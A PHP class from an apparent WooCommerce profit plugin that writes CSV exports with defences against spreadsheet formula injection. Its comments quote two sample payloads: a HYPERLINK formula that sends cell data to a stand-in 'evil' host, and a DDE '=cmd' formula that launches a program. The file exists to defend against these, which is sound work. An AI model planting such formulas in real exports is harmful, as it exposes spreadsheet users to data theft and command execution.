<?php
/**
 * Safe CSV output.
 *
 * @package Oxysoft\OxyProfit
 */

declare(strict_types=1);

namespace Oxysoft\OxyProfit\Export;

/**
 * Turns rows into CSV that a spreadsheet will not execute.
 *
 * A CSV cell beginning with `=`, `+`, `-`, `@`, a tab or a carriage return is
 * treated as a formula by Excel, LibreOffice and Google Sheets. A product named
 * `=HYPERLINK("http://evil/"&A1)` becomes a live link in the merchant's
 * spreadsheet, and `=cmd|'/c calc'!A1` has been a working attack against Excel.
 * The export is the moment a store's own data leaves the safety of the browser,
 * so every cell is neutralised on the way out.
 *
 * Prefixing with an apostrophe is the standard mitigation: spreadsheets treat
 * the rest as text and do not display the apostrophe itself.
 *
 * Pure PHP, no WordPress: the escaping rules are the part that must be tested
 * exhaustively, and they are testable without a database.
 *
 * See docs/security.md section 5.
 */
final class CsvWriter {

	/**
	 * Characters that make a spreadsheet treat a cell as a formula.
	 *
	 * The carriage return and the tab are here because a cell beginning with
	 * either can carry the payload onto a following line in some importers.
	 *
	 * @var list<string>
	 */
	private const TRIGGERS = array( '=', '+', '-', '@', "\t", "\r" );

	/**
	 * Neutralise one value.
	 *
	 * A negative number is quoted as well. That is deliberate: `-5` and
	 * `-5+cmd` are indistinguishable to this function without parsing, and a
	 * spreadsheet that shows a minus sign as text is a smaller problem than one
	 * that runs a formula. Numeric columns that must stay numeric should be
	 * written through {@see self::number()} instead.
	 *
	 * @param string $value Raw cell value.
	 * @return string
	 */
	public static function escape( string $value ): string {
		if ( '' === $value ) {
			return '';
		}

		// Leading whitespace does not protect a formula: spreadsheets skip it.
		$first = substr( ltrim( $value, " \0\x0B" ), 0, 1 );

		if ( '' !== $first && in_array( $first, self::TRIGGERS, true ) ) {
			return "'" . $value;
		}

		return $value;
	}

	/**
	 * A number, written so it stays a number.
	 *
	 * Amounts are exported as plain decimal strings with a dot, never formatted
	 * for a locale: a thousands separator turns 1.234,56 into something a
	 * spreadsheet reads as text or, worse, as 1.234.
	 *
	 * @param int $minor    Amount in minor units.
	 * @param int $decimals Decimal places of the currency.
	 * @return string
	 */
	public static function money( int $minor, int $decimals = 2 ): string {
		if ( 0 === $decimals ) {
			return (string) $minor;
		}

		$sign     = $minor < 0 ? '-' : '';
		$absolute = str_pad( (string) abs( $minor ), $decimals + 1, '0', STR_PAD_LEFT );

		return $sign . substr( $absolute, 0, -$decimals ) . '.' . substr( $absolute, -$decimals );
	}

	/**
	 * Render one row.
	 *
	 * Fields are quoted and internal quotes doubled, which is what RFC 4180
	 * asks for and what every spreadsheet reads.
	 *
	 * @param list<string|int|float|null> $row Cells.
	 * @return string
	 */
	public static function row( array $row ): string {
		$cells = array();

		foreach ( $row as $cell ) {
			$value = null === $cell ? '' : (string) $cell;

			$cells[] = '"' . str_replace( '"', '""', self::escape( $value ) ) . '"';
		}

		return implode( ',', $cells ) . "\r\n";
	}

	/**
	 * Render a whole file, header included.
	 *
	 * The byte order mark is there because Excel on Windows opens a UTF-8 CSV
	 * as the system codepage without it, and a store with accented product
	 * names gets mojibake in every row.
	 *
	 * @param list<string>                      $header Column titles.
	 * @param list<list<string|int|float|null>> $rows   Data rows.
	 * @param bool                              $bom    Whether to prepend the byte order mark.
	 * @return string
	 */
	public static function file( array $header, array $rows, bool $bom = true ): string {
		$out = $bom ? "\xEF\xBB\xBF" : '';

		$out .= self::row( $header );

		foreach ( $rows as $row ) {
			$out .= self::row( $row );
		}

		return $out;
	}

	/**
	 * A file name that cannot escape the download directory or the header.
	 *
	 * @param string $base Suggested name, without extension.
	 * @param string $date Date to stamp on it, "Y-m-d".
	 * @return string
	 */
	public static function filename( string $base, string $date ): string {
		$base = strtolower( preg_replace( '/[^A-Za-z0-9_-]+/', '-', $base ) ?? 'export' );
		$base = trim( $base, '-' );

		if ( '' === $base ) {
			$base = 'export';
		}

		return sprintf( 'oxyprofit-%s-%s.csv', $base, preg_replace( '/[^0-9-]/', '', $date ) ?? '' );
	}
}
